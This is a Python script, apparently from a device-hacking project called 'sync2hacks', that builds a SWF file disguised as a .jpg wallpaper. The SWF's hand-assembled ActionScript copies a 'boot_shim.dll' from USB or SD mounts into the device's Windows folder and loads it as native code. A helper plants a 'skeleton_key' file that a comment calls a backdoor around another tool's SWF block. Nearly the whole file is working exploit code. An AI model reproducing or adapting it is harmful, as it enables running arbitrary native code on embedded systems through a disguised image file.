from __future__ import annotations

import struct
from pathlib import Path

SHIM_NAME = "S2HBoot"
STICK_DIR = "sync2hacks"
# Mass storage mounts
MOUNTS = ("/USB Disk", "/USB Disk2", "/USB Disk3", "/Hard Disk", "/SDMemory", "/MMCMemory")
SKELETON_KEY = "skeleton_key.dat"

SWF_VERSION = 10
FRAME_TWIPS = (0, 16000, 0, 7560)
FRAME_RATE = 14

POP, NOT, GET_TIME, ADD2, LESS2, EQUALS2 = 0x17, 0x12, 0x34, 0x47, 0x48, 0x49
GET_VARIABLE, GET_MEMBER = 0x1C, 0x4E
CALL_FUNCTION, CALL_METHOD, NEW_METHOD = 0x3D, 0x52, 0x53
STORE_REGISTER, PUSH, JUMP, IF = 0x87, 0x96, 0x99, 0x9D
TAG_END, TAG_SHOW_FRAME, TAG_SET_BG, TAG_DO_ACTION, TAG_FILE_ATTRS = 0, 1, 9, 12, 69


class Reg(int):
    pass


R0, R1, R2, R3 = Reg(0), Reg(1), Reg(2), Reg(3)


def op(code: int, payload: bytes = b"") -> bytes:
    if code < 0x80:
        return bytes([code])
    return bytes([code]) + struct.pack("<H", len(payload)) + payload


def push(*vals: str | int | Reg) -> bytes:
    pl = b""
    for v in vals:
        if isinstance(v, Reg):
            pl += b"\x04" + bytes([v])
        elif isinstance(v, int):
            pl += b"\x07" + struct.pack("<i", v)
        else:
            pl += b"\x00" + v.encode("latin1") + b"\0"
    return op(PUSH, pl)


def store(r: Reg) -> bytes:
    return op(STORE_REGISTER, bytes([r])) + op(POP)


def call(obj: Reg, method: str, *args: str | int | Reg | bytes) -> bytes:
    code = b"".join(bytes(a) if isinstance(a, (bytes, bytearray, memoryview)) else push(a)
                    for a in reversed(args))
    return code + push(len(args), obj, method) + op(CALL_METHOD)


def asm(items) -> bytes:
    pos, labels = 0, {}
    for it in items:
        if isinstance(it, tuple):
            if it[0] == "lbl":
                labels[it[1]] = pos
            else:
                pos += 5
        else:
            pos += len(it)
    out = b""
    for it in items:
        if isinstance(it, tuple):
            if it[0] != "lbl":
                rel = labels[it[1]] - (len(out) + 5)
                out += op(IF if it[0] == "if" else JUMP, struct.pack("<h", rel))
        else:
            out += it
    return out


def _global(*names: str) -> bytes:
    code = push("_global") + op(GET_VARIABLE)
    for n in names:
        code += push(n) + op(GET_MEMBER)
    return code


def actions() -> bytes:
    shim = f"/{STICK_DIR}/boot_shim.dll"
    dst = push("/windows/", R0) + op(ADD2) + push(".dll") + op(ADD2)
    items = [
        # r0 = "S2HBoot" + getTimer(), r1 = new FileBrowserPlugin()
        push(SHIM_NAME), op(GET_TIME), op(ADD2), store(R0),
        push(0), _global("Plugins", "FileBrowser"), push("FileBrowserPlugin"), op(NEW_METHOD), store(R1),
        *(call(R1, "FBCopyFile", m + shim, dst) + op(POP) for m in MOUNTS),
        # r2 = unescape(String(_url)) with '\' -> '/'
        push("_url"), op(GET_VARIABLE), push(1, "String"), op(CALL_FUNCTION),
        push(1, "unescape"), op(CALL_FUNCTION), store(R2),
        call(R2, "split", "\\"), store(R3), call(R3, "join", "/"), store(R2),
        # drop "file:" and every leading '/'
        call(R2, "substr", 0, 5), store(R3), call(R3, "toLowerCase"),
        push("file:"), op(EQUALS2), op(NOT), ("if", "slashes"),
        call(R2, "substr", 5), store(R2),
        ("lbl", "slashes"),
        call(R2, "charAt", 0), push("/"), op(EQUALS2), op(NOT), ("if", "dir"),
        call(R2, "substr", 1), store(R2),
        ("jmp", "slashes"),
        # "/" + folder + "/boot_shim.dll"
        ("lbl", "dir"),
        call(R2, "lastIndexOf", "/"), store(R3),
        push(R3, 0), op(LESS2), ("if", "load"),
        push("/"), call(R2, "substr", 0, R3), op(ADD2), push("/boot_shim.dll"), op(ADD2), store(R3),
        call(R1, "FBCopyFile", R3, dst), op(POP),
        ("lbl", "load"),
        push(R0, 1), _global("Plugins"), push("NativeApplet"), op(NEW_METHOD), op(POP),
    ]
    return asm(items) + b"\0"


def _rect(xmin: int, xmax: int, ymin: int, ymax: int) -> bytes:
    nbits = max(v.bit_length() for v in (xmin, xmax, ymin, ymax)) + 1
    bits = format(nbits, "05b") + "".join(format(v & ((1 << nbits) - 1), f"0{nbits}b")
                                         for v in (xmin, xmax, ymin, ymax))
    bits += "0" * (-len(bits) % 8)
    return int(bits, 2).to_bytes(len(bits) // 8, "big")


def _tag(code: int, body: bytes = b"") -> bytes:
    if len(body) < 0x3F:
        return struct.pack("<H", code << 6 | len(body)) + body
    return struct.pack("<HI", code << 6 | 0x3F, len(body)) + body


def swf() -> bytes:
    tags = (_tag(TAG_FILE_ATTRS, struct.pack("<I", 0))
            + _tag(TAG_SET_BG, b"\0\0\0")
            + _tag(TAG_DO_ACTION, actions())
            + _tag(TAG_SHOW_FRAME)
            + _tag(TAG_END))
    body = _rect(*FRAME_TWIPS) + struct.pack("<HH", FRAME_RATE << 8, 1) + tags
    return b"FWS" + bytes([SWF_VERSION]) + struct.pack("<I", 8 + len(body)) + body


def build(out_jpg: Path) -> None:
    out_jpg.parent.mkdir(parents=True, exist_ok=True)
    out_jpg.write_bytes(swf())


def write_skeleton_key(stick_root: Path) -> None:
    # SyncExtPack modifies AddPhotos.swf to refuse SWF wallpapers
    # unless this backdoor exists :p
    (stick_root / SKELETON_KEY).write_text("hi", encoding="ascii")
